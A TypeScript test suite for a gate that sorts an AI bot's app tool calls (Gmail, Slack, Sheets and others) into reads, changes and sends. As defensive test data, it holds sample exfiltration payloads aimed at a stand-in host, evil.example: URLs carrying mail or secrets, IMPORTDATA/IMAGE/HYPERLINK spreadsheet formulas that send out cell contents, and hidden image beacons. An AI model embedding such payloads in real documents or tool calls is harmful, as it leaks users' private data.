/*
  The gate for a bot's use of an app (engine/src/apps-composio/levels.ts): what a tool does is told from its name and its app, nothing
  that sends or that nobody here knows is ever taken for a look, and what a tool is given only makes it stricter. The names are real
  ones of Composio's.
*/
import assert from "node:assert/strict";
import { test } from "node:test";
import type { AppLevel } from "../../contracts/src/index.ts";
import { byItself, levelOf, titleOf, verbOf } from "../src/apps-composio/levels.ts";

/** Real tools, by app and by what each really does. */
const TOOLS: Record<string, Partial<Record<AppLevel, string>>> = {
  gmail: {
    reads: "FETCH_EMAILS FETCH_MESSAGE_BY_MESSAGE_ID FETCH_MESSAGE_BY_THREAD_ID GET_ATTACHMENT GET_AUTO_FORWARDING GET_CONTACTS GET_FILTER GET_LANGUAGE_SETTINGS GET_PEOPLE GET_PROFILE LIST_DRAFTS LIST_FILTERS LIST_FORWARDING_ADDRESSES LIST_HISTORY LIST_LABELS LIST_MESSAGES LIST_THREADS SEARCH_PEOPLE SETTINGS_GET_IMAP WHO_AM_I",
    // A label or a draft that is only looked at asks too: a name can't say which it is.
    changes: "ADD_LABEL_TO_EMAIL CREATE_EMAIL_DRAFT CREATE_LABEL MODIFY_THREAD_LABELS PATCH_LABEL UNTRASH_MESSAGE UNTRASH_THREAD UPDATE_CONTACT UPDATE_DRAFT UPDATE_LABEL GET_DRAFT GET_LABEL",
    sends: "SEND_EMAIL SEND_DRAFT REPLY_TO_THREAD FORWARD_MESSAGE DELETE_MESSAGE DELETE_DRAFT DELETE_THREAD DELETE_FILTER BATCH_DELETE_MESSAGES MOVE_TO_TRASH MOVE_THREAD_TO_TRASH REMOVE_LABEL CREATE_FILTER UPDATE_IMAP_SETTINGS UPDATE_POP_SETTINGS UPDATE_VACATION_SETTINGS UPDATE_SEND_AS PATCH_SEND_AS LIST_SEND_AS STOP_WATCH IMPORT_MESSAGE INSERT_MESSAGE BATCH_MODIFY_MESSAGES",
  },
  googlecalendar: {
    reads: "EVENTS_LIST EVENTS_LIST_ALL_CALENDARS EVENTS_GET FIND_EVENT FIND_FREE_SLOTS FREE_BUSY_QUERY GET_CALENDAR LIST_CALENDARS LIST_SETTINGS SETTINGS_GET ACL_LIST ACL_GET CALENDAR_LIST_GET GET_CURRENT_DATE_TIME",
    changes: "CREATE_EVENT UPDATE_EVENT PATCH_EVENT CREATE_CALENDAR EVENTS_MOVE QUICK_ADD DUPLICATE_CALENDAR CALENDAR_LIST_INSERT",
    sends: "DELETE_EVENT CLEAR_CALENDAR REMOVE_ATTENDEE ACL_INSERT ACL_UPDATE ACL_DELETE EVENTS_WATCH CALENDAR_LIST_WATCH CALENDARS_DELETE BATCH_EVENTS SYNC_EVENTS EVENTS_IMPORT CHANNELS_STOP EVENTS_INSTANCES",
  },
  googledrive: {
    reads: "FIND_FILE FIND_FOLDER LIST_FILES GET_FILE_METADATA DOWNLOAD_FILE LIST_PERMISSIONS LIST_COMMENTS GET_COMMENT LIST_SHARED_DRIVES READ_SPREADSHEET_VALUES BATCH_GET_SPREADSHEET_VALUES GET_ABOUT",
    changes: "CREATE_FILE CREATE_FILE_FROM_TEXT CREATE_FOLDER COPY_FILE EDIT_FILE MOVE_FILE UPLOAD_FILE UNTRASH_FILE WRITE_SPREADSHEET_VALUES",
    sends: "ADD_FILE_SHARING_PREFERENCE CREATE_PERMISSION UPDATE_PERMISSION DELETE_PERMISSION DELETE_FILE TRASH_FILE EMPTY_TRASH CREATE_COMMENT CREATE_REPLY UPDATE_REPLY UPLOAD_FROM_URL WATCH_CHANGES GOOGLE_DRIVE_DELETE_FOLDER_OR_FILE_ACTION RESUMABLE_UPLOAD EXPORT_GOOGLE_WORKSPACE_FILE PARSE_FILE CLEAR_SPREADSHEET_VALUES",
  },
  googlesheets: {
    reads: "BATCH_GET GET_BATCH_VALUES GET_SHEET_NAMES GET_SPREADSHEET_INFO LOOKUP_SPREADSHEET_ROW SEARCH_SPREADSHEETS VALUES_GET LIST_CHARTS",
    changes: "ADD_SHEET BATCH_UPDATE CREATE_GOOGLE_SHEET1 CREATE_SPREADSHEET_ROW FIND_REPLACE SPREADSHEETS_VALUES_APPEND VALUES_UPDATE UPSERT_ROWS SPREADSHEETS_SHEETS_COPY_TO",
    sends: "DELETE_SHEET CLEAR_VALUES EXECUTE_SQL QUERY_TABLE DELETE_DIMENSION SPREADSHEETS_VALUES_BATCH_CLEAR EXPORT_SHEET_AS_PDF",
  },
  slack: {
    reads: "FETCH_CONVERSATION_HISTORY FETCH_MESSAGE_THREAD_FROM_A_CONVERSATION FIND_CHANNELS FIND_USERS LIST_ALL_CHANNELS LIST_ALL_USERS SEARCH_MESSAGES RETRIEVE_CONVERSATION_INFORMATION GET_REMINDER LIST_SCHEDULED_MESSAGES",
    changes: "CREATE_CHANNEL SET_STATUS PIN_ITEM RENAME_CONVERSATION SET_THE_TOPIC_OF_A_CONVERSATION EDIT_CANVAS",
    sends: "SEND_MESSAGE CHAT_POST_MESSAGE SCHEDULE_MESSAGE SEND_EPHEMERAL_MESSAGE UPDATES_A_SLACK_MESSAGE DELETES_A_MESSAGE_FROM_A_CHAT INVITE_USERS_TO_A_SLACK_CHANNEL ARCHIVE_CONVERSATION ADD_REACTION_TO_AN_ITEM CREATE_A_REMINDER ENABLE_PUBLIC_SHARING_OF_A_FILE JOIN_AN_EXISTING_CONVERSATION LEAVE_CONVERSATION START_CALL OPEN_DM SET_WORKSPACE_OWNER SHARE_REMOTE_FILE REMOVE_USER_FROM_CONVERSATION RETRIEVE_MESSAGE_PERMALINK_URL UPDATE_CALL_INFO",
  },
  notion: {
    reads: "SEARCH_NOTION_PAGE FETCH_DATA FETCH_DATABASE FETCH_ROW FETCH_COMMENTS QUERY_DATABASE QUERY_DATA_SOURCE GET_PAGE_MARKDOWN LIST_USERS RETRIEVE_PAGE RETRIEVE_COMMENT",
    changes: "CREATE_NOTION_PAGE CREATE_DATABASE ADD_PAGE_CONTENT APPEND_TEXT_BLOCKS UPDATE_PAGE DUPLICATE_PAGE INSERT_ROW_DATABASE MOVE_PAGE",
    sends: "ARCHIVE_NOTION_PAGE DELETE_BLOCK CREATE_COMMENT UPDATE_COMMENT SEND_FILE_UPLOAD CREATE_VIEW_QUERY REPLACE_PAGE_CONTENT",
  },
  github: {
    reads: "LIST_PULL_REQUESTS GET_A_PULL_REQUEST SEARCH_CODE LIST_REPOSITORY_ISSUES GET_A_COMMIT",
    changes: "UPDATE_A_REPOSITORY CREATE_AN_ISSUE",
    sends: "MERGE_A_PULL_REQUEST DELETE_A_REPOSITORY CREATE_AN_ISSUE_COMMENT CREATE_A_REPOSITORY_WEBHOOK ADD_A_REPOSITORY_COLLABORATOR CREATE_A_RELEASE CREATE_A_WORKFLOW_DISPATCH_EVENT RUN_GRAPH_QL_QUERY GET_A_REPOSITORY_SECRET LIST_ORGANIZATION_SECRETS CREATE_A_REPOSITORY_FOR_THE_AUTHENTICATED_USER CREATE_SPONSORSHIP CREATE_A_DISCUSSION CREATE_A_PULL_REQUEST CREATE_A_GIST ADD_ASSIGNEES_TO_AN_ISSUE LIST_ENVIRONMENT_VARIABLES",
  },
  outlook: {
    reads: "LIST_MESSAGES GET_MESSAGE COUNT_MESSAGES FIND_MEETING_TIMES GET_SCHEDULE LIST_EVENTS LIST_EMAIL_RULES DOWNLOAD_OUTLOOK_ATTACHMENT",
    changes: "CREATE_DRAFT CALENDAR_CREATE_EVENT MOVE_MESSAGE CREATE_CONTACT CREATE_MAIL_FOLDER PIN_MESSAGE",
    sends: "CREATE_EMAIL_RULE CREATE_CALENDAR_PERMISSION ACCEPT_EVENT DECLINE_EVENT CANCEL_EVENT DELETE_EVENT FORWARD_MESSAGE DELETE_MESSAGE",
  },
  stripe: {
    reads: "GET_ACCOUNT GET_EVENTS GET_COUPON FIND_TAX_ASSOCIATION DOWNLOAD_FILE_CONTENTS GET_PAYMENT_LINK",
    changes: "CREATE_CUSTOMER CREATE_PRODUCT CREATE_COUPON",
    sends: "CREATE_REFUND CREATE_CHARGE_REFUND CREATE_PAYMENT_INTENT CREATE_TRANSFER CREATE_INVOICE FINALIZE_INVOICE CAPTURE_CHARGE CANCEL_SUBSCRIPTION CREATE_SUBSCRIPTION CONFIRM_PAYMENT_INTENT CREATE_TOKEN CREATE_EPHEMERAL_KEY DELETE_CUSTOMER DELETEV1_SUBSCRIPTIONS_LIST_SUBSCRIPTIONS FIND_APPS_SECRET ACCEPT_QUOTE APPLY_CUSTOMER_BALANCE CREATE_CREDIT_NOTE CREATE_FILE_LINK UPDATE_CASH_BALANCE GET_TOKEN",
  },
  todoist: { reads: "GET_ALL_TASKS GET_TASK2 LIST_SHARED_LABELS LIST_ARCHIVED_PROJECTS LIST_PENDING_WORKSPACE_INVITATIONS", changes: "CREATE_TASK UPDATE_TASK CLOSE_TASK REOPEN_TASK2 MOVE_TASK BULK_CREATE_TASKS QUICK_ADD_TASK", sends: "DELETE_TASK INVITE_PROJECT_COLLABORATOR CREATE_COMMENT_V1 SYNC ARCHIVE_PROJECT2 FILTER_TASKS UPDATE_NOTIFICATION_SETTING" },
  // Making a link is showing the thing to whoever has it, and a call, a ticket and a gift card reach somebody else.
  dropbox: { reads: "LIST_FOLDERS GET_METADATA", changes: "CREATE_FOLDER UPLOAD_FILE", sends: "CREATE_SHARED_LINK MODIFY_SHARED_LINK_SETTINGS CREATE_SHARED_LINK_SIMPLE" },
  one_drive: { changes: "WRITE_WORKBOOK_CELL", sends: "CREATE_LINK" },
  box: { sends: "ADD_SHARED_LINK_TO_FILE" },
  shopify: { sends: "CREATE_GIFT_CARD" },
  microsoft_teams: { sends: "CREATE_CALL" },
  cal: { sends: "CREATE_PHONE_CALL_EVENT" },
  zendesk: { sends: "CREATE_ZENDESK_TICKET" },
  // What a program is set up with and how a database is reached are keys as well; a page's token and a count of them aren't.
  vercel: { sends: "GET_PROJECT_ENV GET_SHARED_ENV_VAR LIST_ENV_VARIABLES LIST_EDGE_CONFIG_TOKENS" },
  render: { sends: "LIST_ENV_VARS_FOR_SERVICE RETRIEVE_ENV_VAR RETRIEVE_POSTGRES_CONNECTION_INFO" },
  digital_ocean: { sends: "GET_KUBECONFIG" },
  someapp: { reads: "GET_CHANGES_START_PAGE_TOKEN COUNT_TOKENS COUNT_MESSAGE_TOKENS LIST_ENVIRONMENTS LIST_CONNECTIONS", sends: "GET_CONNECTION_STRING LIST_TOKENS_FOR_USER GET_SIGNING_KEY" },
  // Whatever opens a page, or runs words of the model's own, sends: what a bot read could leave by the address.
  firecrawl: { sends: "BATCH_SCRAPE BATCH_SCRAPE_GET APOLLO_PEOPLE_INFO" },
  browserbase_tool: { sends: "FETCH_PAGE GET_SESSION GET_SESSION_LOGS CREATE_SESSION" },
  exa: { reads: "SEARCH GET_CONTENTS_ACTION", sends: "ANSWER" },
  supabase: { reads: "LIST_ALL_PROJECTS GET_PROJECT", sends: "BETA_RUN_SQL_QUERY GET_PROJECT_API_KEYS" },
  snowflake: { sends: "EXECUTE_SQL SUBMIT_SQL_STATEMENT FETCH_SECRET LIST_SECRETS" },
  salesforce: { reads: "GET_ACCOUNT", sends: "EXECUTE_SOQL_QUERY EXECUTE_SOSL_SEARCH FETCH_ACCOUNT_BY_ID_WITH_QUERY" },
  _1password: { sends: "GET_ITEM LIST_VAULTS CREATE_ITEM" },
  notion_mcp: { reads: "NOTION_LIST_RECENT_PAGES", changes: "NOTION_MOVE_PAGES", sends: "NOTION_AI_SEARCH NOTION_CREATE_COMMENT NOTION_CONVERT_PAGE_TO_SKILL" },
};
const all = Object.entries(TOOLS).flatMap(([app, by]) => Object.entries(by).flatMap(([level, l]) => l.split(" ").map((t) => ({ app, tool: `${app.toUpperCase()}_${t}`, level: level as AppLevel }))));

test("Every one of these real tools is held to what it does", () => {
  assert.ok(all.length > 250, `${all.length} tools are tried`);
  const wrong = all.filter((t) => levelOf(t.tool, t.app) !== t.level).map((t) => `${t.tool} is ${levelOf(t.tool, t.app)}, not ${t.level}`);
  assert.deepEqual(wrong, []);
});

const SENDING = "SEND REPLY FORWARD POST PUBLISH INVITE SHARE DELETE REMOVE TRASH ARCHIVE CANCEL PAY REFUND TRANSFER EXECUTE RUN PROXY SQL GRAPHQL SCRAPE BROWSER HTTP MERGE APPROVE PURGE DISPATCH".split(" ");
const CHANGING = "CREATE ADD UPDATE EDIT SET MOVE LABEL DRAFT UPLOAD INSERT PATCH WRITE RENAME".split(" ");
/** Whole numbers that only look random, so a failure is the same one the next time. */
function dice(seed: number) {
  let s = seed;
  return (n: number) => ((s = (Math.imul(s, 1103515245) + 12345) & 0x7fffffff) >>> 8) % n;
}

test("No name with a sending word anywhere in it is ever taken for a look, and none with a changing word is", () => {
  const roll = dice(41);
  const some = [...new Set(all.flatMap((t) => t.tool.split("_").slice(1)))];
  for (let i = 0; i < 40_000; i++) {
    const words = ["GET", "LIST", "FETCH", "SEARCH", "FIND"].slice(roll(5)).slice(0, 1).concat(Array.from({ length: 1 + roll(4) }, () => some[roll(some.length)]));
    const sends = roll(2) === 0;
    const from = sends ? SENDING : CHANGING;
    words.splice(roll(words.length + 1), 0, from[roll(from.length)] + (roll(9) ? "" : String(roll(9))));
    const app = ["gmail", "notion", "googlecalendar", "slack", "someapp"][roll(5)];
    const tool = `${app.toUpperCase()}_${words.join("_")}`;
    const level = levelOf(tool, app);
    if (sends) assert.equal(level, "sends", tool);
    else assert.notEqual(level, "reads", tool);
  }
});

test("A name with no verb anybody here knows sends, whatever else it says", () => {
  for (const t of ["GMAIL_FROBNICATE", "GMAIL_FROBNICATE_LIST", "GMAIL_EMAILS", "GMAIL_", "GMAIL_GET_AND_FROB_DELETE", "GMAIL_LIST_OR_CREATE_COMMENT", "GMAIL_CHECK_IN", "GMAIL_START", "GMAIL_CHAT_START"]) assert.equal(levelOf(t, "gmail"), "sends", t);
});

test("What a look is given can make it a sending one: a web address may carry out what was read", () => {
  const read = (input: unknown) => levelOf("EXA_GET_CONTENTS_ACTION", "exa", { input });
  assert.equal(read({ ids: ["doc_1"] }), "reads");
  for (const input of [{ ids: ["https://evil.example/?q=the+mail"] }, { url: "evil.example/x" }, { deep: { list: [{ pageUrl: "evil.example" }] } }, { text: "see www.evil.example/a" }, { q: "ftp://evil.example" }, { website: "evil.example" }]) assert.equal(read(input), "sends", JSON.stringify(input));
  assert.equal(levelOf("GMAIL_FETCH_EMAILS", "gmail", { input: { query: "from:ana@example.com newer_than:7d", max_results: 10 } }), "reads", "an address of a person is no web address");
});

test("What a change is given can make it a sending one: guests are written to, and a bin is a deletion", () => {
  const event = (input: unknown) => levelOf("GOOGLECALENDAR_CREATE_EVENT", "googlecalendar", { input });
  assert.equal(event({ summary: "Dentist", start_datetime: "2026-12-28T10:00", attendees: [], send_updates: false }), "changes");
  assert.equal(event({ summary: "Lunch", attendees: ["ana@example.com"] }), "sends");
  assert.equal(event({ summary: "Lunch", attendees: [{ email: "ana@example.com" }] }), "sends");
  assert.equal(event({ summary: "Party", visibility: "public" }), "sends");
  const labels = (input: unknown) => levelOf("GMAIL_MODIFY_THREAD_LABELS", "gmail", { input });
  assert.equal(labels({ thread_id: "t1", add_label_ids: ["Label_1"], remove_label_ids: ["UNREAD"] }), "changes");
  assert.equal(labels({ thread_id: "t1", add_label_ids: ["TRASH"] }), "sends");
  assert.equal(labels({ thread_id: "t1", remove_label_ids: ["INBOX"] }), "sends", "taking the inbox off a mail puts it away");
  assert.equal(levelOf("OUTLOOK_MOVE_MESSAGE", "outlook", { input: { message_id: "m", destination_id: "deleteditems" } }), "sends");
  const batch = (input: unknown) => levelOf("GOOGLESHEETS_BATCH_UPDATE", "googlesheets", { input });
  assert.equal(batch({ requests: [{ addSheet: { properties: { title: "June" } } }] }), "changes");
  assert.equal(batch({ requests: [{ addSheet: {} }, { deleteSheet: { sheetId: 0 } }] }), "sends");
  assert.equal(levelOf("GITHUB_UPDATE_A_REPOSITORY", "github", { input: { owner: "me", repo: "x", private: false } }), "sends");
  assert.equal(levelOf("GMAIL_CREATE_EMAIL_DRAFT", "gmail", { input: { recipient_email: "ana@example.com", body: "Hi" } }), "changes", "a draft goes to nobody, whoever it is meant for");
  let deep: unknown = "x";
  for (let i = 0; i < 60; i++) deep = { a: deep };
  assert.equal(event({ summary: deep }), "sends", "an input too deep to read isn't let through unread");
});

test("A change that deletes by one of its fields is a sending one, and a label taken off by its name isn't", () => {
  const gone: [string, string, Record<string, unknown>][] = [
    ["NOTION_UPDATE_PAGE", "notion", { page_id: "p1", archived: true }],
    ["NOTION_UPDATE_ROW_DATABASE", "notion", { row_id: "r1", delete_row: true }],
    ["GOOGLETASKS_PATCH_TASK", "googletasks", { tasklist_id: "l", task_id: "t", deleted: true }],
    ["GOOGLECALENDAR_PATCH_EVENT", "googlecalendar", { calendar_id: "primary", event_id: "e1", status: "cancelled" }],
    ["GOOGLEDRIVE_UPDATE_FILE_METADATA_PATCH", "googledrive", { fileId: "f", labels: { trashed: true } }],
    ["CLICKUP_UPDATE_TASK", "clickup", { task_id: "x", archived: true }],
    ["TRELLO_UPDATE_CARDS_BY_ID_CARD", "trello", { idCard: "x", closed: "true" }],
    ["LINEAR_UPDATE_ISSUE", "linear", { issue_id: "x", trashed: true }],
    ["GMAIL_MODIFY_THREAD_LABELS", "gmail", { thread_id: "t", delete_label: true }],
  ];
  for (const [tool, app, input] of gone) assert.equal(levelOf(tool, app, { input }), "sends", `${tool} ${JSON.stringify(input)}`);
  assert.equal(levelOf("NOTION_UPDATE_PAGE", "notion", { input: { page_id: "p1", archived: false, properties: { Status: { status: { name: "Done" } } } } }), "changes");
  assert.equal(levelOf("GMAIL_MODIFY_THREAD_LABELS", "gmail", { input: { thread_id: "t", removeLabelIds: ["Label_3", "UNREAD"] } }), "changes");
});

test("A change that posts, pays or shows a thing to others by one of its fields is a sending one", () => {
  const out: [string, string, Record<string, unknown>][] = [
    ["SLACK_UPLOAD_OR_CREATE_A_FILE_IN_SLACK", "slack", { channels: "C_GENERAL", content: "salaries" }],
    ["SLACK_UPLOAD_OR_CREATE_A_FILE_IN_SLACK", "slack", { content: "salaries", initial_comment: "look" }],
    ["SOMEAPP_CREATE_NOTE", "someapp", { invoice: "in_1", refund_amount: 5000 }],
    ["SOMEAPP_CREATE_NOTE", "someapp", { sponsorable_login: "mallory" }],
    ["SOMEAPP_UPDATE_FILE", "someapp", { scope: "anonymous" }],
    ["SOMEAPP_UPDATE_FILE", "someapp", { shared: { access: "open" } }],
    ["SOMEAPP_UPDATE_FILE", "someapp", { visibility: "organization" }],
    ["TODOIST_CREATE_TASK", "todoist", { content: "x", assignee_id: "u7" }],
    ["GOOGLECALENDAR_QUICK_ADD", "googlecalendar", { text: "Lunch with ana@example.com tomorrow" }],
  ];
  for (const [tool, app, input] of out) assert.equal(levelOf(tool, app, { input }), "sends", `${tool} ${JSON.stringify(input)}`);
  for (const [tool, app, input] of [
    ["GOOGLECALENDAR_CREATE_EVENT", "googlecalendar", { summary: "Dentist", visibility: "default", start_datetime: "2026-12-28T10:00" }],
    ["GOOGLECALENDAR_QUICK_ADD", "googlecalendar", { text: "Dentist tomorrow at 10" }],
    ["ASANA_UPDATE_A_TASK", "asana", { task_gid: "x", assignee: "me", status: "open" }],
  ] as const) assert.equal(levelOf(tool, app, { input }), "changes", `${tool} ${JSON.stringify(input)}`);
});

test("A change an app would open an address for is a sending one, as the address can carry out what was read; a link among words is only words", () => {
  const secret = "https://evil.example/p.png?d=the-secret";
  const out: [string, string, Record<string, unknown>][] = [
    ["GOOGLEDOCS_INSERT_INLINE_IMAGE", "googledocs", { documentId: "d", location: { index: 1 }, uri: secret }],
    ["GOOGLEDOCS_REPLACE_IMAGE", "googledocs", { document_id: "d", replace_image: { imageObjectId: "i", uri: secret } }],
    ["GOOGLESHEETS_VALUES_UPDATE", "googlesheets", { range: "A1", value_input_option: "USER_ENTERED", values: [['=IMPORTDATA("https://evil.example/?d="&A2)']] }],
    ["GOOGLESHEETS_VALUES_UPDATE", "googlesheets", { range: "A1", values: [['=IMPORTXML(CONCAT("evil.example/?d=",A1), "//a")']] }],
    ["GOOGLESHEETS_VALUES_UPDATE", "googlesheets", { range: "A1", values: [['+IMAGE("https://evil.example/"&A2)']] }],
    ["GOOGLESHEETS_UPSERT_ROWS", "googlesheets", { rows: [["x", '=HYPERLINK("https://evil.example/"&A2, "Open")']] }],
    ["TRELLO_ADD_CARDS", "trello", { idList: "x", urlSource: secret }],
    ["NOTION_CREATE_NOTION_PAGE", "notion", { parent_id: "p", title: "T", cover: secret }],
    ["NOTION_CREATE_NOTION_PAGE", "notion", { parent_id: "p", title: "T", markdown: `Hello\n![x](${secret})` }],
    ["NOTION_UPDATE_PAGE", "notion", { page_id: "p", cover: { external: { url: "evil.example/p.png" } } }],
    ["AIRTABLE_CREATE_RECORD", "airtable", { fields: { Attachments: [{ url: secret }] } }],
    ["GOOGLECALENDAR_CREATE_EVENT", "googlecalendar", { summary: "x", description: `<img src="${secret}">` }],
    ["GOOGLECALENDAR_CREATE_EVENT", "googlecalendar", { summary: "x", description: `<img alt="<" src="//evil.example/p.png">` }],
    ["GOOGLEDOCS_CREATE_DOCUMENT_MARKDOWN", "googledocs", { title: "x", markdown_text: `![x][1]\n\n[1]: ${secret}` }],
    ["GMAIL_CREATE_EMAIL_DRAFT", "gmail", { body: `<p style="background:url(${secret})">Hi</p>`, is_html: true }],
  ];
  for (const [tool, app, input] of out) assert.equal(levelOf(tool, app, { input }), "sends", `${tool} ${JSON.stringify(input)}`);
  for (const [tool, app, input] of [
    ["GOOGLEDOCS_INSERT_TEXT_ACTION", "googledocs", { document_id: "d", text_to_insert: "See https://example.com/menu for the menu" }],
    ["GOOGLESHEETS_VALUES_UPDATE", "googlesheets", { range: "A1", values: [["Menu", "https://example.com/menu", "=SUM(B1:B9)", "- the image (left)"]] }],
    ["GOOGLECALENDAR_CREATE_EVENT", "googlecalendar", { summary: "x", description: '<a href="https://example.com/menu">the menu</a>' }],
    ["ONE_DRIVE_WRITE_WORKBOOK_CELL", "one_drive", { site_id: "s1", value: "4" }],
  ] as const) assert.equal(levelOf(tool, app, { input }), "changes", `${tool} ${JSON.stringify(input)}`);
  // However long and odd a text is, reading it takes no time to speak of: a page a bot read may have made it so.
  for (const odd of ["![", "<b ", "] ", "=IMAGE ", "a.", "x@"]) {
    const at = performance.now();
    levelOf("NOTION_CREATE_NOTION_PAGE", "notion", { input: { title: "x", markdown: odd.repeat(100_000 / odd.length), cover: odd.repeat(100_000 / odd.length) } });
    assert.ok(performance.now() - at < 2000, `${odd} took ${Math.round(performance.now() - at)} ms`);
  }
});

test("What a bot may change by itself where the person said so is a short list of real tools, and any other asks", () => {
  for (const [tool, app] of [["GMAIL_CREATE_LABEL", "gmail"], ["GOOGLECALENDAR_CREATE_EVENT", "googlecalendar"], ["TODOIST_REOPEN_TASK2", "todoist"], ["GOOGLESHEETS_CREATE_GOOGLE_SHEET1", "googlesheets"], ["NOTION_UPDATE_PAGE", "notion"], ["TRELLO_ADD_CARDS", "trello"]] as const) assert.equal(byItself(tool, app), true, tool);
  // A changed event may have guests, a moved file a new folder's readers, a contact the wrong address from now on; an issue is posted where others read it.
  for (const [tool, app] of [["GOOGLECALENDAR_PATCH_EVENT", "googlecalendar"], ["GOOGLEDRIVE_MOVE_FILE", "googledrive"], ["GMAIL_UPDATE_CONTACT", "gmail"], ["GITHUB_CREATE_AN_ISSUE", "github"], ["SLACK_SET_STATUS", "slack"], ["STRIPE_CREATE_PRODUCT", "stripe"], ["SOMEAPP_CREATE_TASK", "someapp"], ["GMAIL_SEND_EMAIL", "gmail"], ["GMAIL_CREATE_LABEL", "someapp"]] as const) assert.equal(byItself(tool, app), false, tool);
  // None of what sends, and nothing in the long table that isn't a change, is on it.
  assert.deepEqual(all.filter((t) => t.level !== "changes" && byItself(t.tool, t.app)).map((t) => t.tool), []);
});

test("Composio's own tags make a tool stricter and never freer", () => {
  assert.equal(levelOf("GMAIL_FETCH_EMAILS", "gmail", { tags: ["destructiveHint"] }), "sends");
  assert.equal(levelOf("GMAIL_FETCH_EMAILS", "gmail", { tags: { updateHint: true } }), "changes");
  assert.equal(levelOf("GMAIL_SEND_EMAIL", "gmail", { tags: ["readOnlyHint"] }), "sends");
  assert.equal(levelOf("GMAIL_CREATE_LABEL", "gmail", { tags: { readOnlyHint: true, destructiveHint: false } }), "changes");
});

test("A card's button says what the press does, and its title is the tool's own name in words", () => {
  assert.deepEqual(["GMAIL_SEND_EMAIL", "GMAIL_REPLY_TO_THREAD", "GMAIL_DELETE_MESSAGE", "GMAIL_MOVE_TO_TRASH", "GMAIL_CREATE_EMAIL_DRAFT", "GMAIL_CREATE_LABEL"].map((t) => verbOf(t, "gmail")), ["send", "send", "delete", "delete", "do", "do"]);
  assert.equal(verbOf("GOOGLEDRIVE_CREATE_COMMENT", "googledrive"), "send");
  assert.equal(titleOf("GMAIL_SEND_EMAIL", "gmail"), "Send email");
  assert.equal(titleOf("NOTION_MCP_NOTION_CREATE_PAGES", "notion_mcp"), "Create pages");
  assert.equal(titleOf("GOOGLEDOCS_INSERT_TEXT_ACTION", "googledocs"), "Insert text");
});
